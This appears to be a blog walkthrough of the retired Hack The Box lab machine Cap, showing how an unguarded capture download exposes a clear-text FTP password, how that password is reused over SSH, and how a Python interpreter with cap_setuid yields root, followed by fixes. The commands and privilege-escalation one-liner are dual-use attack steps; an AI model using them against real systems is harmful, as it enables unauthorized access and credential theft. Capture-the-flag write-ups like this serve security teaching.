---
layout: post
title: "The Packet That Confessed"
subtitle: "HTB Cap, where a numbered capture gives away a password and Python wears root's badge"
date: 2026-12-09 19:30:00 -0800
permalink: /2026/12/09/the-packet-that-confessed.html
description: "HTB Cap walkthrough. An exposed packet capture reveals an FTP password reused for SSH, then a Python capability opens the root account."
image: /assets/og/the-packet-that-confessed.png
tags: [hackthebox, writeup]
---

The dashboard calls it a security snapshot. Five seconds of traffic, bottled and shelved behind a number. One bottle holds an FTP login in clear text. The web app lets you change the number in the address, so the bottle marked `0` belongs to anyone who knows how to count backward. From there Cap has a second bad habit: Python can change its own user ID. Two small permissions, each easy to excuse in isolation. Together they hand you the machine.

```
        C A P                         (easy · linux)
        =====
        /data/0  ->  /download/0
            |           |
            |           +--> FTP password in a packet capture
            v
        password reused for SSH
            |
            v
        python3.8 + cap_setuid  ->  root
                                  . . .
```

Cap is retired on Hack The Box. We tested this route on our own US VIP+ instance from a Kali VM over the Machines VPN. The target address changes each time it spawns, so use the address on your machine page where this post says `<target>`.

## 0x01 · three doors on the wire

Start with the services. There is no reason to guess at a web exploit before you know what else answers.

```bash
nmap -sC -sV -Pn -p 21,22,80 <target>
```

```text
21/tcp  open  ftp   vsftpd 3.0.3
22/tcp  open  ssh   OpenSSH 8.2p1 Ubuntu
80/tcp  open  http  Gunicorn
```

The web page identifies itself as a Security Dashboard. It links to a capture feature. Visit a capture and the address contains a plain numeric ID. The interesting question is whether that number is an authorization boundary or merely a filing label.

## 0x02 · the bottle marked zero

Request `/data/0`. It answers, and its Download button points at `/download/0`. We did not need a wordlist. We changed one number in a URL the application had already shown us.

```bash
curl -fsS http://<target>/data/0 | grep -i download
curl -fsS http://<target>/download/0 -o 0.pcap
file 0.pcap
```

The file is a real packet capture. Read the FTP requests, including their arguments:

```bash
tshark -r 0.pcap -Y ftp.request -T fields \
  -e ftp.request.command -e ftp.request.arg
```

```text
USER  nathan
PASS  Buck3tH4TF0RM3!
```

FTP put the password on the wire without encryption. The dashboard then published the recording through an object ID it did not guard. The leak is not a clever packet trick. It is a file cabinet with a glass door and numbers painted on the drawers.

## 0x03 · one password, two locks

Port 22 was open in the first scan. Try the captured credential against SSH. On our instance, it logged in as `nathan` and `~/user.txt` was readable. Submit the flag to HTB; I leave its value out of this post.

```bash
ssh nathan@<target>
cat ~/user.txt
```

The important move is the reuse. A password stolen from one protocol worked on another service. If the SSH login had failed, the capture would still have been a leak. Here it was also the front door.

## 0x04 · Python with the wrong badge

Once inside, look for binaries carrying Linux capabilities. These are narrow privileges attached to executables. Cap's Python interpreter carries `cap_setuid`, which lets code running under that interpreter change its effective user ID.

```bash
getcap -r / 2>/dev/null | grep python
# /usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

The path matters. Run that interpreter, set UID to zero, and read the root flag. We verified the process reported `uid=0(root)` before reading `/root/root.txt`.

```bash
/usr/bin/python3.8 -c \
  "import os; os.setuid(0); os.system('id; cat /root/root.txt')"
```

No kernel exploit. No brute force. The box let a general purpose interpreter act as root whenever it chose. A capability on a scripting language is a capability on every script an untrusted user can write.

## 0x05 · what the dark left behind

The web app exposed someone else's capture because it treated a predictable ID as permission. FTP supplied a secret in plain text. SSH accepted that same secret. Python carried a power its user should never have held. Each step crossed a seperate trust boundary, and every crossing was visible in the terminal if you stopped to ask what the last result actually proved.

The fix starts at those boundaries: authorize every capture download, retire clear text FTP, keep service credentials distinct, and remove `cap_setuid` from the Python binary. The packet did not attack the box. It confessed what the box had already decided to trust.

```text
[ tape ends ]  witness excused.
+---------------------- EOF --+
```
